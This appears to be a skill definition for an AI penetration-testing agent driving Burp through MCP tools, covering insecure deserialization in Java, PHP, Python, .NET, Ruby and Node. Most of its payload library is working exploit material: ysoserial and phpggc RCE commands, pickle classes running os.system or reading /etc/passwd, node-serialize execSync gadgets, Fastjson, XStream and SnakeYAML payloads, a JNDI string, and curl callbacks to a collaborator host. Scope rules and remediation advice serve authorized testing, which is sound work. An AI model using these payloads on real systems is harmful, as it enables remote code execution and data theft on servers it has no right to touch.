---
skill: insecure-deserialization
name: Insecure Deserialization Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A08:2021]
cwe: [CWE-502]
tags: [vapt, deserialization, rce, java, php, python, dotnet, ruby, node]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, base64_encode, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, sample_tokens, language_hint]
outputs: [findings.json, poc/, evidence/]
---

# Insecure Deserialization

## Purpose
Detect deserialization of attacker-controlled data — enabling RCE
via gadget chains. Covers Java, PHP, Python, .NET, Ruby, Node.js.
This is a **dedicated** skill; `41-code-injection` has a small
deserialization subsection that overlaps — cross-reference both, do
not duplicate findings.

## When to Use
- Endpoints accepting serialized blobs:
  - `view=base64(...)`, `token=...`, `session=...`, `data=...`,
    `state=...`
  - Cookies that look base64/hex/binary
  - Request bodies with serialized content (`rO0AB...` = Java,
    `O:...` = PHP, `gASV...` = Python pickle, `AAEAAAD...` = .NET,
    `BAh...` = Ruby Marshal)
  - JSON that includes serialized sub-fields
- Endpoints consuming RMI / JMX / JMS / HTTP invoker (Java)
- `.NET` ViewState, SessionState
- PHP `unserialize` via cookies (`laravel_session`, `symfony`,
  `wordpress_*`)
- Python `pickle.loads` via API (ML model loading, cache)
- Ruby `Marshal.load` (Rails cookies)
- Node `node-serialize` (`_$$ND_FUNC$$_`)
- Kubernetes / Docker / OCI image imports
- AMQP / Kafka messages consumed by app

## Preconditions & Signals
- Response/request contains base64 blob.
- Cookie value is base64.
- Request body has binary / hex.
- Serialized magic bytes in body:
  - `rO0AB` (Java `ObjectOutputStream`, base64)
  - `AC ED 00 05` (Java, raw)
  - `O:` or `a:` (PHP serialize)
  - `gASV` or `gAJ...` (Python pickle)
  - `AAEAAAD/////` (.NET BinaryFormatter)
  - `BAh` (Ruby Marshal)
  - `\x04\x08` (Ruby Marshal raw)
  - `80 04` (Python pickle protocol 2)
  - `80 05` (Python pickle protocol 5)
  - `\x1F\x8B` (gzip — maybe compressed payload)
- Error messages reveal class names / stack traces.
- Framework indicators: Spring, Rails, Django, Laravel, Symfony,
  ASP.NET.
- `Content-Type: application/x-java-serialized-object`
- `Content-Type: application/x-amf` (Flash/AMF)
- `Content-Type: application/vnd.php.serialized`

## Agent Workflow

### Phase 0 — Identify deserialization surfaces
1. **Enumerate candidates** via `get_proxy_history` + `get_sitemap`.
   Look for:
   - Base64 values in cookies / params / bodies
   - Content-Types: `application/x-java-serialized-object`,
     `application/x-amf`, `application/vnd.php.serialized`, `*+json`
     with serialized fields
   - Cookie names: `session`, `remember`, `auth`, `token`, `state`,
     `data`, `cart`, `prefs`, `user`, `profile`, `laravel_session`,
     `symfony`, `PHPSESSID`, `JSESSIONID`
   - JSON body keys: `data`, `token`, `state`, `payload`, `object`,
     `session`, `viewState`
   - Java endpoints: `/httpinvoker/*`, `/remoting/*`, `/rmi`, `/jmx`,
     `/jms`
   - Endpoints accepting `.ser` / `.bin` uploads

2. **Decode candidate** — base64-decode, check magic bytes, identify
   language:
   ```
   rO0AB      -> Java ObjectOutputStream (base64)
   AC ED 00 05 -> Java raw
   O:...      -> PHP serialize
   a:...      -> PHP serialize array
   gASV / gAJ -> Python pickle
   \x80\x04    -> Python pickle v4
   \x80\x05    -> Python pickle v5
   AAEAAAD//// -> .NET BinaryFormatter
   \x04\x08    -> Ruby Marshal
   ```

3. **Confirm deserialization** — send a benign serialized object
   back; observe acceptance (200). If rejected → not deserializing.
   If accepted → deserialization confirmed, time to exploit.

### Phase 1 — Java deserialization
4. **Confirm Java serialization** — decode base64 → check `AC ED 00
   05` magic. If yes → target.
5. **Craft payload** — use `ysoserial` (or `ysoserial-generator`):
   - `CommonsCollections1` through `CommonsCollections7` (most
     common)
   - `Spring1`, `Spring2` (Spring)
   - `Hibernate1`, `Hibernate2`
   - `JRMPClient` (two-stage — requires attacker JRMP listener)
   - `URLDNS` (DNS-only proof — safest, no RCE)
   - `FileUpload1`, `FileUpload2`
   - `AspectJWeaver` (file write)
   - `C3P0`, `BeanShell1`, `Groovy1`, `Jython1`, `MozillaRhino1`
   - `MyFaces1`, `Myfaces2`
   - `ROME`
   - `Vaadin1`
   - `Wicket1`
   - `Click1`
   - `JSON1`
   - `Clojure`
6. **Encode** — base64-encode the ysoserial output.
7. **Send** — place in cookie / param / body. Observe response or
   OOB.
8. **URLDNS first** — safest proof:
   ```bash
   java -jar ysoserial.jar URLDNS "http://COLLAB/x" | base64
   ```
   Send; observe collaborator DNS/HTTP callback.
9. **RCE probe** — use `CommonsCollections1` (if URLDNS hits):
   ```bash
   java -jar ysoserial.jar CommonsCollections1 "curl http://COLLAB/x" | base64
   ```
10. **Two-stage** — `JRMPClient` with `ysoserial.exploit.JRMPListener`
    for blind RCE.
11. **JNDI injection** — via `JdbcRowSetImpl` (if `InitialContext.lookup`
    reachable):
    ```bash
    java -jar ysoserial.jar Jdk7u21 ... 
    ```
    Or via log4shell-adjacent JNDI (`ldap://COLLAB`).

### Phase 2 — PHP deserialization
12. **Confirm PHP serialize** — decode → starts with `O:` (object)
    or `a:` (array) → target.
13. **Craft payload** — use `phpggc`:
    ```bash
    phpggc Laravel/RCE1 system id
    phpggc Monolog/RCE1 system id -b
    phpggc Symfony/RCE4 system id
    phpggc Guzzle/FW1 /var/www/html/shell.php /path/to/shell.php
    phpggc Slim/RCE1 system id
    phpggc WordPress/...
    ```
    - `-b` = base64 encode.
    - `-u` = URL encode.
    - `-o` = output to file.
14. **Common gadget chains**:
    - Laravel (RCE via `PENDING` / `--host` / `--port`)
    - Symfony
    - Monolog (RCE via `__toString` + log file)
    - Guzzle (file write via `FileCookieJar`)
    - Slim
    - Doctrine
    - Yii
    - WordPress
15. **Send** — cookie (`laravel_session`, `symfony`), body, param.
16. **Confirm** — OOB (via `Guzzle/FW1` writing to `/tmp/x` then read
    via `80`), RCE (`id` output), or DNS callback.

### Phase 3 — Python deserialization
17. **Confirm Python pickle** — decode → `\x80\x02`, `\x80\x04`,
    `\x80\x05` (protocol), or `gASV`, `gAJ` (base64).
18. **Craft pickle payload**:
    ```python
    import pickle, os, base64
    class RCE:
        def __reduce__(self):
            return (os.system, ('id',))
    payload = base64.b64encode(pickle.dumps(RCE()))
    ```
19. **Send** — endpoint accepting pickle (e.g., `/api/predict` for
    ML models, `/api/load` for cache, `.pkl` upload).
20. **Confirm** — RCE output or OOB callback.

**Python pickle one-liner**
```python
import pickle, base64, os
class R:
    def __reduce__(self): return (os.system, ('id',))
base64.b64encode(pickle.dumps(R())).decode()
```

**Python pickle — OOB**
```python
class R:
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB/pickle',))
```

### Phase 4 — .NET deserialization
21. **Confirm .NET BinaryFormatter** — decode → `AAEAAAD/////` magic.
22. **Craft payload** — `ysoserial.net`:
    ```bash
    ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c id" -o base64
    ysoserial.exe -g ObjectDataProvider -f ViewState -c "cmd /c id" -o base64
    ```
23. **Common formatters**:
    - `BinaryFormatter`
    - `LosFormatter`
    - `ObjectStateFormatter`
    - `NetDataContractSerializer`
    - `SoapFormatter`
    - `JavaScriptSerializer` (with type)
    - `Json.NET` (TypeNameHandling)
24. **ViewState** — ASP.NET ViewState deserialization:
    - Check for `__VIEWSTATE` in response.
    - If `EnableViewStateMac` is `false` → forge ViewState.
    - Use `ysoserial.net -g X -f ViewState -c "cmd"`.
    - Check `__VIEWSTATEGENERATOR`, `__EVENTVALIDATION` for key leaks.
25. **JSON.Net TypeNameHandling** — if app uses `$type` in JSON:
    ```json
    {"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework", "MethodName":"Start", "MethodParameters":{"$type":"System.Collections.ArrayList", "$values":["cmd","/c id"]}, "ObjectInstance":{"$type":"System.Diagnostics.Process, System.Diagnostics"}}
    ```
26. **Confirm** — RCE output or OOB.

### Phase 5 — Ruby deserialization
27. **Confirm Ruby Marshal** — decode → `\x04\x08` (Ruby 1.8) or
    `BAh` (base64).
28. **Craft payload** — use `universal deserialisation gadget` or
    existing Rails gadget chains:
    ```ruby
    # Marshal.load payload (using evil gem)
    # OR Rails ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy
    ```
29. **Rails cookie deserialization** — if session cookie is
    base64 + `--` + HMAC, forge if secret leaks.
30. **Confirm** — OOB callback.

### Phase 6 — Node.js deserialization
31. **Confirm `node-serialize`** — base64 value contains `_$$ND_FUNC$$_`
    marker.
32. **Craft payload**:
    ```json
    {"username":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}
    ```
33. **Send** — cookie / param / body.
34. **Confirm** — RCE output or OOB.

### Phase 7 — Confirm + consolidate
35. Confirm with OOB (safest) — no need to execute command.
36. If OOB confirmed, escalate to `id` output only if safe.
37. One finding per root cause (Java deserialization, PHP
    deserialization, etc.).
38. Write `findings.json`, `poc/`, `evidence/`.

## Payload Library

**Detection — magic bytes**
```
Java (base64):    rO0AB...
Java (raw):       AC ED 00 05
PHP:              O:8:"stdClass":0:{}       (object)
                  a:1:{s:3:"key";s:3:"val";}  (array)
Python pickle:    \x80\x04\x95... (proto 4)
                  \x80\x05\x95... (proto 5)
                  gASV... (base64)
.NET:             AAEAAAD/////...
Ruby Marshal:     \x04\x08...
                  BAh... (base64)
Node serialize:   base64 with _$$ND_FUNC$$_
```

**Detection — Content-Type**
```
application/x-java-serialized-object
application/x-amf
application/vnd.php.serialized
application/x-ruby-marshal
application/x-python-pickle
application/octet-stream (with binary)
```

**Java — ysoserial payloads**
```bash
# URLDNS — safest detection (OOB only)
java -jar ysoserial.jar URLDNS "http://COLLAB/x" | base64

# RCE via CommonsCollections
java -jar ysoserial.jar CommonsCollections1 "curl http://COLLAB/cc1" | base64
java -jar ysoserial.jar CommonsCollections5 "curl http://COLLAB/cc5" | base64
java -jar ysoserial.jar CommonsCollections6 "curl http://COLLAB/cc6" | base64
java -jar ysoserial.jar CommonsBeanutils1 "curl http://COLLAB/cbu1" | base64
java -jar ysoserial.jar Hibernate1 "curl http://COLLAB/hib" | base64
java -jar ysoserial.jar Spring1 "curl http://COLLAB/sp1" | base64
java -jar ysoserial.jar Spring2 "curl http://COLLAB/sp2" | base64
java -jar ysoserial.jar JRMPClient "COLLAB:1099" | base64
java -jar ysoserial.jar FileUpload1 "write;/tmp/x;id" | base64
java -jar ysoserial.jar AspectJWeaver "/tmp/x\nid" | base64
```

**Java — JRMP two-stage (blind RCE)**
```bash
# Terminal 1 — listener
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "curl http://COLLAB/rce"

# Terminal 2 — send JRMPClient payload
java -jar ysoserial.jar JRMPClient "COLLAB:1099" | base64
```

**PHP — phpggc payloads**
```bash
# Base64-encoded RCE
phpggc Laravel/RCE1 system id -b
phpggc Laravel/RCE5 "system id" -b
phpggc Monolog/RCE1 system id -b
phpggc Symfony/RCE4 system id -b
phpggc Slim/RCE1 system id -b
phpggc Guzzle/FW1 /var/www/html/shell.php /path/to/shell.php -b
phpggc WordPress/RCE1 system id -b
phpggc Yii/RCE1 system id -b
phpggc Doctrine/RCE1 system id -b
```

**PHP — unserialize via Laravel cookie**
```
Cookie: laravel_session=<base64-payload>
```

**PHP — unserialize via Symfony cookie**
```
Cookie: symfony=<base64-payload>
```

**PHP — unserialize via generic param**
```
?data=O:8:"stdClass":0:{}
```

**Python pickle — basic RCE**
```python
import pickle, base64, os

class RCE:
    def __reduce__(self):
        return (os.system, ('id',))

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)
```

**Python pickle — OOB callback**
```python
class OOB:
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB/pickle',))
```

**Python pickle — file read**
```python
class Read:
    def __reduce__(self):
        return (eval, ("open('/etc/passwd').read()",))

# Or via builtins:
class Read2:
    def __reduce__(self):
        return (__import__('builtins').eval, ("open('/etc/passwd').read()",))
```

**Python pickle — no-call variant (safe detection)**
```python
class Probe:
    def __reduce__(self):
        return (print, ('PICKLE_EXECUTED',))
```
(Safe — prints only; confirms deserialization without RCE.)

**.NET — ysoserial.net payloads**
```bash
# BinaryFormatter RCE
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c id" -o base64
ysoserial.exe -g ObjectDataProvider -f BinaryFormatter -c "cmd /c id" -o base64

# ViewState
ysoserial.exe -g TypeConfuseDelegate -f ViewState -c "cmd /c id" -o base64

# LosFormatter
ysoserial.exe -g ObjectDataProvider -f LosFormatter -c "cmd /c id" -o base64

# NetDataContractSerializer
ysoserial.exe -g TypeConfuseDelegate -f NetDataContractSerializer -c "cmd /c id" -o base64

# JSON.Net TypeNameHandling
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "cmd /c id" -o base64
```

**.NET — JSON.Net TypeNameHandling payload**
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd", "/c id"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System"
  }
}
```

**ASP.NET ViewState — detection**
```
POST /page.aspx HTTP/1.1
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<base64>&__EVENTVALIDATION=<base64>&__VIEWSTATEGENERATOR=<hex>
```
Check `EnableViewStateMac`:
- `false` → forgeable (RCE).
- `true` → need machineKey (from `web.config` leak, `38`).

**Ruby Marshal — payload**
```ruby
# Requires a gadget gem or custom class with _load
# Universal deserialization gadget (Ruby 2.x):
# Use 'universal_deserialization' gem / template
```
(Detection-first: send a benign Marshal payload to see if endpoint
deserializes.)

**Ruby — benign detection**
```ruby
# Marshal.dump({a: 1}) = "\x04\b{\x06:\x06ai\x06"
# Base64: BAh7BjoGYWkG
```
Send → if 200 with data echoed → deserialization confirmed.

**Node.js — node-serialize payload**
```json
{"username":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}
```

**Node.js — node-serialize OOB**
```json
{"username":"_$$ND_FUNC$$_function(){require('http').get('http://COLLAB/ns')}()"}
```

**Node.js — `serialize-to-js` (different gadget)**
```javascript
// Similar — serialize-to-js eval's input
```

**AMF (Flash) — deserialization**
```
Content-Type: application/x-amf
```
(Tool: `amf3` decoder — rare modern target.)

**Kryo (Java) deserialization**
```
Binary magic: 01 00 ... 
```

**Hessian (Java) deserialization**
```
Binary magic: c 02 ...
```

**XStream (Java XML) deserialization**
```xml
<sorted-set>
  <string>foo</string>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command>
          <string>id</string>
        </command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</sorted-set>
```

**SnakeYAML (Java) deserialization**
```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://COLLAB/"]
  ]]
]
```
(Loads `javax.script.ScriptEngineManager` with remote classloader —
OOB confirm.)

**Jackson (Java) — `enableDefaultTyping`**
```json
["java.lang.ProcessBuilder", ["id"]]
```
(If Jackson has default typing enabled.)

**Fastjson (Java) deserialization**
```json
{"@type":"java.net.Inet4Address","val":"COLLAB"}
```
(Detection — DNS callback. If hit → Fastjson exploitable.)

**Fastjson — RCE**
```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://COLLAB/x","autoCommit":true}
```

**Log4j / JNDI** — (covered in `38`, but deserialization-adjacent)
```
${jndi:ldap://COLLAB/x}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Base64 blob with magic bytes | Deserialization likely |
| URLDNS callback (Java) | Java deserialization confirmed |
| `id` output / OOB callback | RCE confirmed |
| Pickle executes `print` | Python deserialization confirmed |
| ViewState without MAC | .NET RCE |
| `_$$ND_FUNC$$_` accepted | Node deserialization |
| Benign Marshal accepted | Ruby deserialization confirmed |
| `@type` DNS callback (Fastjson) | Fastjson confirmed |
| `!!javax.script.ScriptEngineManager` OOB | SnakeYAML confirmed |

## False Positives
- Endpoint decodes base64 but doesn't deserialize (e.g., base64
  JSON).
- Endpoint deserializes but with type allowlist (blocks gadgets).
- WAF blocks.
- `.NET` ViewState with MAC enabled (blocks forgery).
- `ysoserial` payload class not on target classpath (gadget
  unavailable).
- Serialized data is signed / MAC'd (blocks tampering).

## Burp MCP Hooks
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater (raw body with binary
  bytes for pickle / Java).
- `base64_encode` for encoding payloads.
- `send_burp_collaborator` for OOB confirm — **use URLDNS / OOB as
  primary detection**, not RCE.
- `get_burp_collaborator_interactions` to confirm DNS/HTTP callbacks.
- Note: `ysoserial` and `phpggc` are **offline** tools — run them
  outside the agent, then upload payload via MCP.
- For Java payloads, if `send_http1_request` has trouble with binary
  bodies (multipart / raw), use `set_active_editor_contents` to
  construct exact raw HTTP request with base64-encoded payload.

## Reporting
Endpoint, param/cookie, language (Java/PHP/Python/.NET/Ruby/Node),
gadget chain, payload (base64, truncated for report), OOB callback log,
RCE output (if any), impact (RCE / file write / SSRF), CVSS (critical).

## Remediation
- Never deserialize untrusted data.
- Use safe formats (JSON with strict schema, Protobuf, MessagePack
  with type allowlist).
- If deserialization required:
  - **Java**: `ObjectInputFilter` (Java 9+) — type allowlist;
    or use `SerialKiller` / `notsoserial` (agent).
  - **PHP**: `allowed_classes` parameter in `unserialize`
    (`unserialize($data, ['allowed_classes' => ['SafeClass']])`);
    prefer JSON.
  - **Python**: use `json` instead of `pickle`; if pickle required,
    use `RestrictedUnpickler` with allowlist.
  - **.NET**: avoid `BinaryFormatter` (deprecated in .NET 5+);
    use `DataContractSerializer` with known types; enable
    `EnableViewStateMac`; use `MachineKey` with strong keys.
  - **Ruby**: avoid `Marshal.load`; use JSON.
  - **Node**: avoid `node-serialize`; use JSON.
- Patch gadget libraries (CommonsCollections, Spring, etc.).
- Run with least privilege.
- Use `SecurityManager` (Java, deprecated) or `JEP 290` filters.
- Monitor deserialization exceptions.
- Do not expose deserialization endpoints to untrusted users.
- For ViewState: enable `EnableViewStateMac=true`, strong
  `machineKey` (rotated), `ViewStateEncryptionMode=Always`.
- For Fastjson: disable `autoType` (`ParserConfig.getGlobalInstance().setAutoTypeSupport(false)`).
- For Jackson: disable default typing.
- For SnakeYAML: use `SafeConstructor`.

## Safety & Rules
- Authorized scope only.
- Use test account.
- **Use URLDNS / OOB first** — safest detection. Only escalate to
  RCE if OOB confirmed.
- Use harmless RCE proof: `id`, `whoami`, `hostname`, `curl COLLAB`.
- Do not run destructive commands.
- Do not persist.
- Stop at proof.
- Do not use real secrets / tokens.
- Do not leave payloads on server.
- Log every request.

## References
- OWASP: "Deserialization Cheat Sheet"
- OWASP Top 10 A08:2021
- CWE-502
- ysoserial (Java), phpggc (PHP), ysoserial.net (.NET)
- "Marshalling Pickles" (frohoff + geohot)
- "Exploiting Deserialization Vulnerabilities in Java" (Matthias Kaiser)
- Fastjson advisories
- PortSwigger: "Insecure deserialization"

## Card

```markdown
---
skill: insecure-deserialization
card: true
full: full/94-insecure-deserialization.md
severity: critical
---
# Insecure Deserialization — Card

## Purpose
Deserialize attacker-controlled data → RCE via gadget chains.

## Load when
- Base64/binary blob in cookie / param / body
- Magic bytes visible (see below)
- Endpoints accepting `.ser`, `.pkl`, `.bin` uploads
- Java / PHP / Python / .NET / Ruby / Node stacks
- Content-Type `application/x-java-serialized-object`, `*+serialized`, `*+pickle`

## Detection magic bytes
| Language | Base64 | Raw |
|---|---|---|
| Java | `rO0AB` | `AC ED 00 05` |
| PHP | `O:`, `a:` | same |
| Python pickle | `gASV`, `gAJ` | `\x80\x02`–`\x80\x05` |
| .NET | `AAEAAAD/////` | `00 01 00 00 00 FF...` |
| Ruby Marshal | `BAh` | `\x04\x08` |
| Node serialize | `_$$ND_FUNC$$_` | same |

## Top payloads (URLDNS/OOB-first for safety)
| Language | Safe probe | RCE |
|---|---|---|
| Java | `ysoserial URLDNS http://COLLAB/x` | `ysoserial CommonsCollections1 "curl COLLAB"` |
| PHP | `O:8:"stdClass":0:{}` | `phpggc Laravel/RCE1 system id -b` |
| Python | `pickle.dumps(print)` | `os.system('id')` via `__reduce__` |
| .NET | benign ViewState | `ysoserial.net TypeConfuseDelegate BinaryFormatter` |
| Node | `_$$ND_FUNC$$_` | `function(){require('child_process').execSync('id')}()` |
| Ruby | benign `Marshal.dump({a:1})` | universal deserialization gadget |

## Tools (offline — run outside agent)
- `ysoserial` (Java)
- `phpggc` (PHP)
- `ysoserial.net` (.NET)
- `python pickle` (built-in)
- `universal_deserialization` (Ruby)

## MCP tools
`send_http1_request`, `set_active_editor_contents` (raw binary
bodies), `base64_encode`, `send_burp_collaborator`,
`get_burp_collaborator_interactions`.

**Caveat:** ysoserial/phpggc run offline — generate payloads
externally, then upload via MCP.

## Confirmed when
- OOB callback (URLDNS / DNS / HTTP) → confirmed
- `id` output visible → RCE confirmed
- File write confirm (via Guzzle/FW1 + read via `80`) → confirmed

## Load full skill for
- Per-language gadget catalogue
- ViewState / JSON.Net / Fastjson specifics
- Two-stage JRMP
- Full remediation per framework

## Cross-refs
- Code injection → `41`
- Log4Shell / JNDI → `38`
- Arbitrary write → `84` · File read → `83`
```